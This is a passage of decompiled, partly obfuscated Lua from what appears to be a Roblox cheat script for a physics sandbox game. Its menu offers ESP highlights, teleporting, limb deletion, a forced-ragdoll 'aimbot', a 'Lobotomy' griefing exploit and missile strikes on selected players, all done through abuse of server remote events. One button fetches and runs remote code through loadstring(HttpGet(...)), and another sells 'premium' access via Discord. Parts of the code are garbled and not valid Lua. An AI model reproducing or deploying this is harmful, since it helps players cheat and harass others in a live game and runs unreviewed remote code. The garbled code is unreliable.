                                        if r308[P] then
                                            d = r308[P];
                                            
                                            d.Destroy(d);
                                            
                                            r308[P] = nil;
                                        end;
                                    end;
                                end; 
                            end;
                        end; 
                    end;
                    
                    return; 
                end;
                toggleObjects = function(arg1_217, ...)
                    h = arg1_217;
                    
                    r305.oh = h;
                    
                    if not h then
                        if r311 then
                            d = r311;
                            
                            d.Disconnect(d);
                        end;
                        
                        if r312 then
                            g = r312;
                            
                            g.Disconnect(g);
                        end;
                        
                        v9 = r308;
                        u = v4[2];
                        v2 = v4[3];
                        
                        for v2, v9 in pairs(v9) do
                            if v9 then
                                v9.Destroy(v9);
                            end;
                            
                            r308[v2] = nil; 
                        end;
                        
                        return;
                    end;
                    
                    refreshObjects();
                    
                    e = workspace.DescendantAdded;
                    
                    r311 = e.Connect(e, function(arg1_218, ...)
                        h = arg1_218;
                        u = r16;
                        
                        if not r305.oh then
                            return;
                        end;
                        
                        if h.IsA(h, "Model") then
                            d = h.Parent;
                            g = d;
                            
                            while not d do
                                if g then
                                    e = e.Parent;
                                end;
                                
                                if d then
                                    
                                    g = isToysFolder(d);
                                end;
                                
                                d = h[r16[u]];
                                
                                if d then
                                    addObjHighlight(h);
                                end;
                                
                                break; 
                            end;
                            
                            d = d;
                            g = d ~= workspace and not isToysFolder(d);
                        end;
                        
                        return; 
                    end);
                    e = workspace.DescendantRemoving;
                    r312 = e.Connect(e, function(arg1_219, ...)
                        h = arg1_219;
                        
                        if B[vm82][h] then
                            d = B[vm82][h];
                            
                            d.Destroy(d);
                            
                            B[vm82][h] = nil;
                        end;
                        
                        return; 
                    end);
                    
                    return; 
                end;
                vm188 = VisualTab;
                
                vm188.CreateToggle(vm188, {
                    ["Name"] = "Player Object ESP   <font face=\"GothamBlack\" color=\"rgb(120,0,120)\">HIGHLIGHT</font>",
                    ["CurrentValue"] = false,
                    ["Callback"] = function(arg1_220, ...)
                        toggleObjects(arg1_220);
                        
                        return; 
                    end
                });
                
                r313 = {};
                isOwnToysFolder = function(arg1_221, ...)
                    u = r16;
                    h = arg1_221;
                    
                    return h.IsA(h, "Folder") and u.match(u, "SpawnedInToys$"); 
                end;
                clearOwn = function(...)
                    v1 = r313;
                    e = 143[3];
                    v1 = 143[1];
                    
                    for e, v2 in v1, pairs(v1) do
                        if v2 then
                            v2.Destroy(v2);
                        end;
                        
                        r313[e] = nil; 
                    end;
                    
                    if r314 then
                        d = r314;
                        
                        d.Disconnect(d);
                    end;
                    
                    if r315 then
                        h = r315;
                        
                        h.Disconnect(h);
                    end;
                    
                    return; 
                end;
                addOwn = function(arg1_222, ...)
                    h = arg1_222;
                    
                    if r313[h] then
                        return;
                    end;
                    
                    e = Instance.new("Highlight");
                    
                    e.FillColor = _G.ObjectHighlightColor;
                    e.OutlineColor = Color3.new(0, 0, 0);
                    e.FillTransparency = 0;
                    e.OutlineTransparency = 0;
                    e.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop;
                    e.Adornee = h;
                    
                    g = game;
                    e.Parent = g.GetService(g, "CoreGui");
                    
                    r313[h] = e;
                    
                    return; 
                end;
                refreshOwn = function(...)
                    v1 = r313;
                    e = 143[3];
                    h = 143[2];
                    
                    for e, v2 in pairs(g) do
                        if not e or not e.Parent then
                            if v2 then
                                v2.Destroy(v2);
                            end;
                            
                            r313[e] = nil;
                        end; 
                    end;
                    
                    u = workspace;
                    v2 = {
                        u.GetChildren(u)
                    };
                    e = u[2];
                    h = u[1];
                    
                    for v1, v2 in ipairs(k(v2)) do
                        u = v1;
                        
                        if isOwnToysFolder(v2) then
                            P = v2.GetDescendants;
                            v4 = P[2];
                            v9 = P[1];
                            
                            for j, P in ipairs(P(v2)) do
                                R = j;
                                
                                if P.IsA(P, "Model") and P.PrimaryPart then
                                    addOwn(P);
                                end; 
                            end;
                        end; 
                    end;
                    
                    return; 
                end;
                vm187 = VisualTab;
                
                vm187.CreateLabel(vm187, "Settings", "Settings");
                
                vm187 = VisualTab;
                
                vm187.CreateColorPicker(vm187, {
                    ["Name"] = "Player Highlight Color",
                    ["Color"] = _G.PlayerHighlightColor,
                    ["Callback"] = function(arg1_223, ...)
                        h = arg1_223;
                        
                        _G.PlayerHighlightColor = h;
                        
                        u = r306;
                        u = ("\xac`\x88\xf5\x18\xba\x88\x08\xf5\xdf\xb8//\xa1\xc6\xe5\x7f(\x07\x06")[1];
                        
                        for v1, v9 in u, pairs(u) do
                            v2 = v1;
                            
                            if v9 then
                                v4 = arg1_223;
                                
                                v9.FillColor = v4;
                            end; 
                        end;
                        
                        return; 
                    end
                });
                
                vm187 = VisualTab;
                
                vm187.CreateColorPicker(vm187, {
                    ["Name"] = "Object Highlight Color",
                    ["Color"] = _G.ObjectHighlightColor,
                    ["Callback"] = function(arg1_224, ...)
                        h = arg1_224;
                        e = arg1_224;
                        
                        _G.ObjectHighlightColor = e;
                        
                        u = r308;
                        
                        for v1, v9 in pairs(g) do
                            v2 = v1;
                            
                            if v9 then
                                v4 = arg1_224;
                                
                                v9.FillColor = v4;
                            end; 
                        end;
                        
                        u = v9[3];
                        
                        for u, v9 in v9[1], pairs(r313) do
                            v2 = u;
                            
                            if v9 then
                                v4 = arg1_224;
                                
                                v9.FillColor = v4;
                            end; 
                        end;
                        
                        return; 
                    end
                });
                
                vm187 = KeybindTab;
                
                vm187.CreateSection(vm187, "Keybinds");
                
                vm187 = KeybindTab;
                
                vm187.CreateButton(vm187, {
                    ["Name"] = "MobileKeyboard  <font face=\"GothamBlack\" color=\"rgb(240,25,56)\">MOBILE</font>",
                    ["Callback"] = function(...)
                        h = game;
                        
                        loadstring(h.HttpGet(h, "https://raw.githubusercontent.com/AZYsGithub/Delta-Scripts/main/MobileKeyboard.txt"))();
                        
                        return; 
                    end
                });
                
                vm187 = r26;
                r316 = vm187.GetMouse(vm187);
                teleportToMouse = function(...)
                    v9 = 405557166268;
                    d = r26[r16[r15("C\xb4.\xe1\xcd\xb5\x1bWB", v9)]];
                    g = d;
                    e = g and d.FindFirstChild(d, "HumanoidRootPart");
                    v1 = not e;
                    
                    if e then
                        v9 = r316.Target;
                        g = v9 and v9.IsA(v9, "BasePart");
                        d = r26[r16[u]];
                    end;
                    
                    d = v1;
                    
                    if not e then
                        return;
                    end;
                    
                    e.CFrame = CFrame.new(r316.Hit.Position + Vector3.new(0, 5, 0));
                    
                    return; 
                end;
                vm177 = KeybindTab;
                
                vm177.CreateKeybind(vm177, {
                    ["Name"] = "Teleport to Mouse\t<font face=\"GothamBlack\" color=\"rgb(180,0,255)\">TELEPORT</font>",
                    ["CurrentKeybind"] = "Z",
                    ["HoldToInteract"] = false,
                    ["Callback"] = teleportToMouse
                });
                
                vm177 = KeybindTab;
                
                vm177.CreateKeybind(vm177, {
                    ["Name"] = "Spawn Pallet  <font face=\"GothamBlack\" color=\"rgb(240,184,111)\">PALLET</font>",
                    ["CurrentKeybind"] = "P",
                    ["HoldToInteract"] = false,
                    ["Callback"] = function(...)
                        h = r26.Character;
                        g = h;
                        
                        if h then
                            e = workspace.CurrentCamera;
                            v1 = e.CFrame.LookVector;
                            u = g.WaitForChild(g, "HumanoidRootPart").Position + v1 * 3;
                            d = SpawnToyRF;
                            
                            d.InvokeServer(d, "PalletLightBrown", CFrame.new(u, u + v1), Vector3.new(0, 5, 0));
                            
                            return;
                        else
                            h = r26.CharacterAdded;
                            
                            g = h.Wait(h);
                        end; 
                    end
                });
                
                vm177 = KeybindTab;
                
                vm177.CreateSection(vm177, "Limb OP ");
                
                deleteLimbs = function(arg1_225, ...)
                    h = arg1_225;
                    
                    if not h then
                        return;
                    end;
                    
                    v2 = "Right Arm";
                    v4 = "Right Leg";
                    v1 = v2[3];
                    u = v2[1];
                    
                    for v1, v9 in u, ipairs(u) do
                        v2 = v1;
                        
                        v4 = h.FindFirstChild(h, v9);
                        
                        if v4 then
                            X = v4.GetChildren;
                            P = X[3];
                            
                            for P, X in X[1], ipairs(X(v4)) do
                                H = P;
                                
                                if X.IsA(X, "Motor6D") or (X.IsA(X, "Weld") or X.IsA(X, "WeldConstraint")) then
                                    X.Destroy(X);
                                end; 
                            end;
                            
                            v4.CFrame = CFrame.new(0, -10000, 0);
                        end; 
                    end;
                    
                    return; 
                end;
                vm177 = KeybindTab;
                
                vm177.CreateKeybind(vm177, {
                    ["Name"] = "Delete Limbs  <font face=\"GothamBlack\" color=\"rgb(7,255,0)\">GRAB</font>   <font face=\"GothamBlack\" color=\"rgb(39,245,218)\">PREMIUM</font>",
                    ["CurrentKeybind"] = "U",
                    ["HoldToInteract"] = false,
                    ["Callback"] = function(...)
                        d = workspace;
                        
                        h = d.FindFirstChild(d, "GrabParts");
                        e = h and h.FindFirstChild(h, "GrabPart");
                        
                        if not e then
                            return;
                        end;
                        
                        v1 = e.FindFirstChild(e, "WeldConstraint");
                        
                        if not v1 or not v1.Part1 then
                            return;
                        end;
                        
                        d = v1.Part1;
                        
                        u = d.FindFirstAncestorOfClass(d, "Model");
                        
                        if not u then
                            return;
                        end;
                        
                        deleteLimbs(u);
                        
                        d = SpawnToyRF;
                        
                        if d then
                            d = SpawnToyRF;
                            
                            d.InvokeServer(d, "PalletLightBrown", e.CFrame, Vector3.new(0, 0, 0));
                        end;
                        
                        return; 
                    end
                });
                
                vm177 = KeybindTab;
                
                vm177.CreateParagraph(vm177, {
                    ["Title"] = "How to use it :",
                    ["Content"] = "Grab a part of a player <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">TORSO</font> or <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">HEAD</font> and <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">RAGDOLL</font> him, then press the Keybind to remove all limbs. A pallet will spawn exactly where the grabbed part is."
                });
                
                r317 = false;
                vm177 = KeybindTab;
                
                vm177.CreateKeybind(vm177, {
                    ["Name"] = "Aimbot player  <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">CLOSEST</font>",
                    ["CurrentKeybind"] = "T",
                    ["HoldToInteract"] = false,
                    ["Callback"] = function(...)
                        r317 = not r317;
                        g = r317;
                        
                        if g then
                            h = game;
                            g = h.GetService(h, "RunService").RenderStepped;
                            
                            r318 = g.Connect(g, function(...)
                                e = r16;
                                h = workspace.CurrentCamera;
                                
                                v4 = r15("3,\xb6\x7f\x1eu\x0b\xaf<", 25537466822259);
                                e = r26[r16[v4]];
                                
                                if not (e and e.FindFirstChild(e, "HumanoidRootPart")) then
                                    return;
                                end;
                                
                                R = v4;
                                
                                X = 96.IsA(96, "Weld");
                                H = 96.IsA(96, "BallSocketConstraint");
                                
                                while X do
                                    if X then
                                        v2.FireServer(v2, 96, 96);
                                    end;
                                    
                                    if ("3,\xb6\x7f\x1eu\x0b\xaf<")(r15, v9(j, 25537466822259)) then
                                    end;
                                    
                                    e.Sit = false;
                                    
                                    e.ChangeState(e, Enum.HumanoidStateType.Running);
                                    e.SetStateEnabled(e, Enum.HumanoidStateType.Seated, false);
                                    e.ChangeState(e, Enum.HumanoidStateType.GettingUp);
                                    
                                    d = B[o[4]];
                                    u = d.GetPlayerFromCharacter(d, e.Parent);
                                    
                                    if u then
                                        
                                        v2 = u.FindFirstChild(u, "IsHeld");
                                    end;
                                    
                                    if u then
                                        u.IsHeld.Value = false;
                                    end;
                                    
                                    v2 = e.FindFirstChild(e, "Ragdolled");
                                    
                                    if v2 then
                                        v2.Value = false;
                                        
                                        break;
                                    end;
                                    
                                    r319 = Instance.new("BodyVelocity");
                                    r320 = Instance.new("BodyAngularVelocity");
                                    r319.MaxForce = Vector3.new(10000000, -10000000, 10000000);
                                    r319.P = 1000000;
                                    r319.Velocity = Vector3.new(math.random(-500, 50), -50, math.random(-50, 50));
                                    r320.MaxTorque = Vector3.new(-10000000, -10000000, -10000000);
                                    r320.P = 1000000;
                                    r320.AngularVelocity = Vector3.new(math.random(-500, 300), math.random(-300, 300), math.random(-500, 500));
                                    r319.Parent = h;
                                    r320.Parent = h;
                                    e.BreakJointsOnDeath = false;
                                    
                                    e.ChangeState(e, Enum.HumanoidStateType.Dead);
                                    
                                    e.RigType = Enum.HumanoidRigType.R15;
                                    
                                    task.delay(2, function(...)
                                        d = r319.Parent;
                                        
                                        if d then
                                            d = r319;
                                            
                                            d.Destroy(d);
                                        end;
                                        
                                        d = r320.Parent;
                                        
                                        if d then
                                            d = r320;
                                            
                                            d.Destroy(d);
                                        end;
                                        
                                        return; 
                                    end);
                                    
                                    return; 
                                end;
                                
                                H = 96.IsA(96, "BallSocketConstraint"); 
                            end);
                        else
                            if r318 then
                                g = r318;
                                
                                g.Disconnect(g);
                            end;
                            
                            return;
                        end; 
                    end
                });
                
                vm177 = r37;
                vm194 = vm177.WaitForChild(vm177, "MenuToys");
                r321 = vm194.WaitForChild(vm194, "SpawnToyRemoteFunction");
                vm177 = r37;
                vm183 = vm177.WaitForChild(vm177, "CharacterEvents");
                r322 = vm183.WaitForChild(vm183, "RagdollRemote");
                vm177 = KeybindTab;
                
                vm177.CreateSection(vm177, "Lobotomy OP");
                
                vm177 = KeybindTab;
                Button = vm177.CreateButton(vm177, {
                    ["Name"] = "Lobotomy    <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">OP</font>   <font face=\"GothamBlack\" color=\"rgb(39,245,218)\">PREMIUM</font>",
                    ["Callback"] = function(...)
                        d = r321;
                        
                        d.InvokeServer(d, "CreatureBlobman", humanoidRootPart.CFrame * CFrame.new(0, 0, -5), Vector3.new(0, -16.157, 0));
                        task.spawn(function(...)
                            while true do
                                d = workspace;
                                h = r26.Name .. "SpawnedInToys";
                                
                                h = d.FindFirstChild(d, h);
                                
                                if h then
                                    
                                    g = h.FindFirstChild(h, "CreatureBlobman");
                                end;
                                
                                if h then
                                    d = h.CreatureBlobman;
                                    
                                    e = d.FindFirstChild(d, "VehicleSeat");
                                    
                                    if e then
                                        g = e.Occupant ~= Humanoid;
                                    end;
                                    
                                    if e then
                                        e.Sit(e, Humanoid);
                                    end;
                                end;
                                
                                task.wait(.1); 
                            end;
                            
                            return; 
                        end);
                        task.spawn(function(...)
                            while true do
                                local function h(...)
                                    h = "IsHeld";
                                    
                                    r26[h].Value = true;
                                    
                                    return; 
                                end;
                                
                                pcall(h);
                                
                                task.wait(); 
                            end;
                            
                            return; 
                        end);
                        task.spawn(function(...)
                            while true do
                                h = 12;
                                e = "task";
                                
                                for h = 1, e do
                                    d = r322;
                                    v2 = h;
                                    
                                    d.FireServer(d, humanoidRootPart, 0); 
                                end;
                                
                                task.wait(); 
                            end;
                            
                            return; 
                        end);
                        
                        return; 
                    end
                });
                vm177 = KeybindTab;
                
                vm177.CreateParagraph(vm177, {
                    ["Title"] = "How it work : ",
                    ["Content"] = "Basically, it breaks grabbing, destroys the house barrier, and prevents us from spawning items."
                });
                
                vm177 = InfoTab;
                
                vm177.CreateSection(vm177, "Premium Info");
                
                vm177 = InfoTab;
                
                vm177.CreateParagraph(vm177, {
                    ["Title"] = "<font face=\"GothamBlack\" color=\"rgb(255,0,0)\">How to get premium ?</font>",
                    ["Content"] = "Join the <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">discord</font>, the price for premium is <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">200 ROBUX</font> To have it permanently."
                });
                
                vm177 = InfoTab;
                Button = vm177.CreateButton(vm177, {
                    ["Name"] = "Copy Discord link",
                    ["Callback"] = function(...)
                        if setclipboard then
                            setclipboard("https://discord.gg/PMk4T9F8ZC");
                        end;
                        
                        return; 
                    end
                });
                vm177 = r37;
                vm195 = vm177.WaitForChild(vm177, "MenuToys");
                r326 = vm195.WaitForChild(vm195, "SpawnToyRemoteFunction");
                vm177 = r37;
                vm191 = vm177.WaitForChild(vm177, "BombEvents");
                r327 = vm191.WaitForChild(vm191, "BombExplode");
                vm190 = r16;
                vm190 = _G.ToyToLoad or vm190;
                vm190 = "Instant";
                
                _G.ToyToLoad = vm190;
                
                vm197 = d;
                
                _G.MaxMissiles = _G.MaxMissiles or 5;
                
                vm190 = r16;
                
                _G.ExplosionMode = _G.ExplosionMode or vm190;
                
                vm197 = d;
                
                _G.ExplosionDelay = _G.ExplosionDelay or .05;
                _G.PredictionTime = .4;
                
                r328 = {};
                r329 = {};
                r330 = false;
                r332 = false;
                r333 = false;
                r334 = 0;
                r335 = .3;
                cleanupBomb = function(arg1_226, arg2_226, ...)
                    e = arg2_226;
                    
                    for z = #e, 1, -1 do
                        if e[v1] == arg1_226 then
                            table.remove(e, v1);
                        end; 
                    end;
                    
                    return; 
                end;
                isValidBomb = function(arg1_227, ...)
                    h = arg1_227;
                    
                    if h then
                        g = h.Parent and (h.PrimaryPart and h.FindFirstChild(h, "PartHitDetector"));
                        d = d;
                    end;
                    
                    return h; 
                end;
                getPredictedCFrame = function(arg1_228, ...)
                    h = arg1_228;
                    e = h.CFrame;
                    
                    if _G.PredictionTime <= 0 then
                        return e;
                    end;
                    
                    v1 = h.Velocity;
                    u = v1.Magnitude;
                    
                    if u < 1 then
                        return e;
                    end;
                    
                    v9 = h.Position + v1.Unit * u * _G.PredictionTime;
                    
                    return CFrame.new(v9, v9 + e.LookVector); 
                end;
                teleportBombToTarget = function(arg1_229, arg2_229, ...)
                    r336 = arg1_229;
                    r337 = arg2_229;
                    
                    if not r336 or (not r336.PrimaryPart or not r337) then
                        return false;
                    end;
                    
                    return pcall(function(...)
                        d = r336;
                        
                        d.SetPrimaryPartCFrame(d, getPredictedCFrame(r337));
                        
                        return; 
                    end); 
                end;
                setupBomb = function(arg1_230, ...)
                    r338 = arg1_230;
                    
                    if not r338 or not r338.Parent then
                        return false;
                    end;
                    
                    if not r330 then
                        return false;
                    end;
                    
                    d = r338;
                    
                    if not d.WaitForChild(d, "ThisToysNumber", 2) then
                        cleanupBomb(r338, r329);
                        
                        return false;
                    end;
                    
                    u = not r338.PrimaryPart;
                    g = 0 < 4;
                    
                    while not u do
                        if u then
                            task.wait(.05);
                            
                            v1 = v1 + .05;
                        end;
                        
                        if not r338.PrimaryPart or not r338.Parent then
                            cleanupBomb(r338, r329);
                            
                            return false;
                        end;
                        
                        g = r338;
                        
                        r339 = g.WaitForChild(g, "Body", 1);
                        
                        if not r339 then
                            cleanupBomb(r338, r329);
                            
                            return false;
                        end;
                        
                        d = 0;
                        
                        if not pcall(function(...)
                            d = SetNetworkOwner;
                            v9 = r15;
                            
                            d.FireServer(d, r339, r339.CFrame);
                            
                            d = r339;
                            h = d.WaitForChild(d, "PartOwner", 0.5);
                            
                            if not h or h.Value ~= r26.Name then
                                return false;
                            end;
                            
                            e = r38;
                            
                            if e then
                                e = r38;
                                
                                g = e.FindFirstChild(e, "Head");
                            end;
                            
                            if e then
                                u = #r328;
                                R = r338;
                                v4 = R[2];
                                R = R[1];
                                
                                for j, H in ipairs(R.GetChildren(R)) do
                                    P = j;
                                    
                                    if H.IsA(H, "BasePart") then
                                        H.CanCollide = false;
                                    end; 
                                end;
                                
                                d = r338;
                                
                                d.SetPrimaryPartCFrame(d, CFrame.new(r38.Head.Position + Vector3.new(0, 1000, 0) + Vector3.new(u % 8 * 6, -math.floor(u / 8) * 6, 0)));
                                task.wait(.2);
                                
                                P = r338;
                                H = {
                                    P.GetChildren(P)
                                };
                                R = P[3];
                                
                                for R, H in P[1], ipairs(k(H)) do
                                    P = R;
                                    
                                    if H.IsA(H, "BasePart") then
                                        H.Anchored = true;
                                    end; 
                                end;
                            end;
                            
                            return; 
                        end) or not r338.Parent then
                            cleanupBomb(r338, r329);
                            
                            return false;
                        end;
                        
                        table.insert(r328, r338);
                        
                        cleanupBomb(r338, r329);
                        
                        g = r338.AncestryChanged;
                        
                        g.Connect(g, function(...)
                            v4 = 17185612701506;
                            
                            if not r338[r16[r15("\x17K\xaa\x87w\x13", v4)]] then
                                cleanupBomb(r338, r328);
                            end;
                            
                            return; 
                        end);
                        
                        return true; 
                    end;
                    
                    g = 0 < 4; 
                end;
                setupExplosionCharacter = function(...)
                    h = r26.Character;
                    
                    if h then
                        r38 = h;
                        d = r26.Name .. "SpawnedInToys";
                        r323 = d;
                        v1 = workspace;
                        d = d;
                        r324 = v1.FindFirstChild(v1, r323) or v1.WaitForChild(v1, r323);
                        r328 = {};
                        r329 = {};
                        u = r325;
                        
                        if u then
                            u = r325;
                            
                            u.Disconnect(u);
                        end;
                        
                        u = r324.ChildAdded;
                        
                        r325 = u.Connect(u, function(arg1_231, ...)
                            r340 = arg1_231;
                            
                            if not r330 then
                                return;
                            end;
                            
                            v9 = r15("k\x02S\x9c", 12014040372698);
                            
                            if r340[r16[v9]] == _G.ToyToLoad then
                                table.insert(r329, r340);
                                task.spawn(function(...)
                                    e = r16;
                                    
                                    task.wait(.15);
                                    
                                    setupBomb(r340);
                                    
                                    return; 
                                end);
                            end;
                            
                            return; 
                        end);
                        R = r324;
                        v4 = R[2];
                        v9 = R[1];
                        
                        for j, R in ipairs(R.GetChildren(R)) do
                            u = j;
                            r341 = R;
                            d = d;
                            
                            if r330 and r341.Name == _G.ToyToLoad then
                                table.insert(r329, r341);
                                task.spawn(function(...)
                                    setupBomb(r341);
                                    
                                    return; 
                                end);
                            end; 
                        end;
                        
                        return;
                    else
                        h = r26.CharacterAdded;
                        
                        g = h.Wait(h);
                    end; 
                end;
                
                setupExplosionCharacter();
                
                vm177 = r26.CharacterAdded;
                
                vm177.Connect(vm177, function(...)
                    task.wait(0.5);
                    
                    setupExplosionCharacter();
                    
                    return; 
                end);
                
                spawnBombs = function(...)
                    if r332 then
                        return;
                    end;
                    
                    e = r38;
                    
                    if not e or not e.FindFirstChild(e, "Head") then
                        return;
                    end;
                    
                    h = tick();
                    
                    if h - r334 < r335 then
                        return;
                    end;
                    
                    v1 = _G.MaxMissiles - (#r328 + #r329);
                    
                    if v1 <= 0 then
                        return;
                    end;
                    
                    r332 = true;
                    r334 = h;
                    
                    r342 = CFrame.new(r38.Head.Position);
                    r343 = Vector3.new(0, 90, 0);
                    
                    for R = 1, v1 do
                        v4 = R;
                        v15 = r26;
                        
                        v12 = v15.FindFirstChild(v15, "CanSpawnToy");
                        
                        if v12 then
                            X = r26.CanSpawnToy.Value;
                        end;
                        
                        d = true;
                        
                        if v12 then
                            task.spawn(function(...)
                                pcall(function(...)
                                    d = r326;
                                    h = _G.ToyToLoad;
                                    
                                    d.InvokeServer(d, h, r342, r343);
                                    
                                    return; 
                                end);
                                
                                return; 
                            end);
                            task.wait(.05);
                        end; 
                    end;
                    
                    task.wait(.2);
                    
                    r332 = false;
                    
                    return; 
                end;
                explodeOnTarget = function(arg1_232, ...)
                    h = arg1_232;
                    
                    if r333 then
                        return false;
                    end;
                    
                    if not h or not h.Character then
                        return false;
                    end;
                    
                    d = h.Character;
                    
                    if not d.FindFirstChild(d, "HumanoidRootPart") then
                        return false;
                    end;
                    
                    v1 = {};
                    v9 = r328;
                    u = 32949386230767[2];
                    v2 = 32949386230767[3];
                    
                    for v2, j in ipairs(g) do
                        v4 = v2;
                        
                        if isValidBomb(j) then
                            table.insert(v1, j);
                        end; 
                    end;
                    
                    if #v1 < _G.MaxMissiles then
                        return false;
                    end;
                    
                    u = {};
                    r333 = true;
                    
                    H = r15("I\x82E\xe3>\xdf8\x9b\xbe(G", 32847048080319);
                    
                    for T = 1, _G[r16[H]] do
                        u[v9] = v1[v9]; 
                    end;
                    
                    v9 = 0;
                    r328 = {};
                    P = H[3];
                    
                    for P, H in H[1], ipairs(u) do
                        v4 = P;
                        
                        if not h.Character then
                            
                        else
                            X = h.Character;
                            
                            e = X.FindFirstChild(X, "HumanoidRootPart");
                            d = true;
                            
                            if not e or not e.Parent then
                                
                            else
                                if isValidBomb(H) then
                                    teleportBombToTarget(H, e);
                                    
                                    r344 = {
                                        {
                                            ["Radius"] = 17.5,
                                            ["TimeLength"] = 2,
                                            ["Hitbox"] = H.FindFirstChild(H, "PartHitDetector"),
                                            ["ExplodesByFire"] = false,
                                            ["MaxForcePerStudSquared"] = 225,
                                            ["Model"] = H,
                                            ["ImpactSpeed"] = 100,
                                            ["ExplodesByPointy"] = false,
                                            ["DestroysModel"] = false,
                                            ["PositionPart"] = e
                                        },
                                        e.Position
                                    };
                                    
                                    if pcall(function(...)
                                        d = r327;
                                        
                                        d.FireServer(d, unpack(r344));
                                        
                                        return; 
                                    end) then
                                        0 = 0 + 1;
                                    end;
                                end;
                                
                                if _G.ExplosionMode == "Sequential" then
                                    task.wait(_G.ExplosionDelay);
                                else
                                    task.wait(.01);
                                end;
                            end;
                        end; 
                    end; 
                end;
                autoSpamLoop = function(...)
                     
                end;
                
                task.spawn(function(...)
                    while true do
                        task.wait(3);
                        
                        for h = #r329, 1, -1 do
                            if not r329[h] or not r329[h].Parent then
                                table.remove(r329, h);
                            end; 
                        end;
                        
                        for h = #r328, 1, -1 do
                            if not isValidBomb(r328[h]) then
                                table.remove(r328, h);
                            end; 
                        end; 
                    end;
                    
                    return; 
                end);
                
                vm177 = ExplosionTab;
                Label = vm177.CreateLabel(vm177, "Missile", "Rocket");
                ExplosionOptionText = function(arg1_233, ...)
                    h = arg1_233;
                    
                    return string.format("\xf0\x9f\x91\xa4 @%s (%s)", h.Name, h.DisplayName or ""); 
                end;
                vm177 = ExplosionTab;
                ExplosionDropdown = vm177.CreateDropdown(vm177, {
                    ["Name"] = "Select Target   <font face=\"GothamBlack\" color=\"rgb(255,128,0)\">TRACK</font>",
                    ["Options"] = {},
                    ["CurrentOption"] = {},
                    ["MultipleOptions"] = false,
                    ["Flag"] = "ExplosionTargetDropdown",
                    ["Callback"] = function(arg1_234, ...)
                        d = arg1_234[1];
                        
                        r331 = d.match(d, "@([%w_]+)");
                        
                        return; 
                    end
                });
                refreshExplosionDropdown = function(...)
                    h = {};
                    u = r222;
                    v1 = u[3];
                    u = u[1];
                    
                    for v1, v9 in u, ipairs(u.GetPlayers(u)) do
                        v2 = v1;
                        
                        if v9 ~= r26 then
                            table.insert(h, ExplosionOptionText(v9));
                        end; 
                    end;
                    
                    d = ExplosionDropdown;
                    
                    d.Refresh(d, h);
                    
                    return; 
                end;
                vm177 = r222.PlayerAdded;
                
                vm177.Connect(vm177, function(...)
                    task.wait(0.5);
                    
                    refreshExplosionDropdown();
                    
                    return; 
                end);
                
                vm177 = r222.PlayerRemoving;
                
                vm177.Connect(vm177, function(...)
                    task.wait(0.5);
                    
                    refreshExplosionDropdown();
                    
                    return; 
                end);
                
                refreshExplosionDropdown();
                
                vm177 = ExplosionTab;
                
                vm177.CreateSection(vm177, "Settings");
                
                vm177 = ExplosionTab;
                
                vm177.CreateSlider(vm177, {
                    ["Name"] = "Missiles per Wave\t<font face=\"GothamBlack\" color=\"rgb(128,0,255)\">SALVO</font>",
                    ["Range"] = {
                        1,
                        10
                    },
                    ["Increment"] = 1,
                    ["CurrentValue"] = _G.MaxMissiles,
                    ["Suffix"] = " missiles",
                    ["Flag"] = "ExplosionMissileSlider",
                    ["Callback"] = function(arg1_235, ...)
                        _G.MaxMissiles = arg1_235;
                        
                        return; 
                    end
                });
                
                vm177 = ExplosionTab;
                
                vm177.CreateDropdown(vm177, {
                    ["Name"] = "Explosion Mode\t<font face=\"GothamBlack\" color=\"rgb(255,64,64)\">BLAST</font>",
                    ["Options"] = {
                        "Instant",
                        "Sequential"
                    },
                    ["CurrentOption"] = {
                        _G.ExplosionMode
                    },
                    ["MultipleOptions"] = false,
                    ["Flag"] = "ExplosionModeDropdown",
                    ["Callback"] = function(arg1_236, ...)
                        _G.ExplosionMode = arg1_236[1];
                        
                        return; 
                    end
                });
                
                vm177 = ExplosionTab;
                
                vm177.CreateSlider(vm177, {
                    ["Name"] = "Delay (Sequential)\t<font face=\"GothamBlack\" color=\"rgb(255,200,0)\">INTERVAL</font>",
                    ["Range"] = {
                        0,
                        .3
                    },
                    ["Increment"] = .01,
                    ["CurrentValue"] = _G.ExplosionDelay,
                    ["Suffix"] = " s",
                    ["Flag"] = "ExplosionDelaySlider",
                    ["Callback"] = function(arg1_237, ...)
                        _G.ExplosionDelay = arg1_237;
                        
                        return; 
                    end
                });
                
                vm177 = ExplosionTab;
                
                vm177.CreateToggle(vm177, {
                    ["Name"] = "Auto Spam   <font face=\"GothamBlack\" color=\"rgb(0,255,0)\">RAPID</font>",
                    ["CurrentValue"] = false,
                    ["Flag"] = "ExplosionAutoSpamToggle",
                    ["Callback"] = function(arg1_238, ...)
                        r330 = arg1_238;
                        
                        if r330 then
                            task.spawn(autoSpamLoop);
                        end;
                        
                        return; 
                    end
                });
                
                vm177 = ExplosionTab;
                
                vm177.CreateParagraph(vm177, {
                    ["Title"] = "<b>Missile Explosion</b>",
                    ["Content"] = "When auto-spam is enabled, it is recommended to avoid sudden or fast movements."
                });
                
                vm177 = MiscTab;
                
                vm177.CreateLabel(vm177, "Silent Aim", "Target");
                
                vm177 = GrabEvents;
                extendGrabLineRemoteEvent = vm177.WaitForChild(vm177, "ExtendGrabLine");
                vm211 = game;
                GrabPartsModel = vm211.GetService(vm211, "ReplicatedFirst").GrabParts;
                maxDistance = 30;
                pcDistance = 19;
                
                _G.ActualFakeGrabParts = nil;
                
                currentGrabbedPart = nil;
                CheckNetworkOwnerShipOnPart = function(arg1_239, arg2_239, ...)
                    h = arg1_239;
                    v1 = typeof(h) == "Instance";
                    
                    if v1 and (h.FindFirstChild(h, "PartOwner") and h.PartOwner.Value == r26.Name) then
                        u = d;
                        v1 = not arg2_239 and true;
                        
                        if v1 then
                            return v1;
                        else
                            g = h.PartOwner;
                        end;
                    end;
                    
                    return false; 
                end;
                isPlayerCharacter = function(arg1_240, ...)
                    h = arg1_240;
                    
                    if not h or not h.Parent then
                        return false;
                    end;
                    
                    d = h.Parent;
                    
                    return d.FindFirstChildOfClass(d, "Humanoid") ~= nil; 
                end;
                isPlayerInPlot = function(arg1_241, ...)
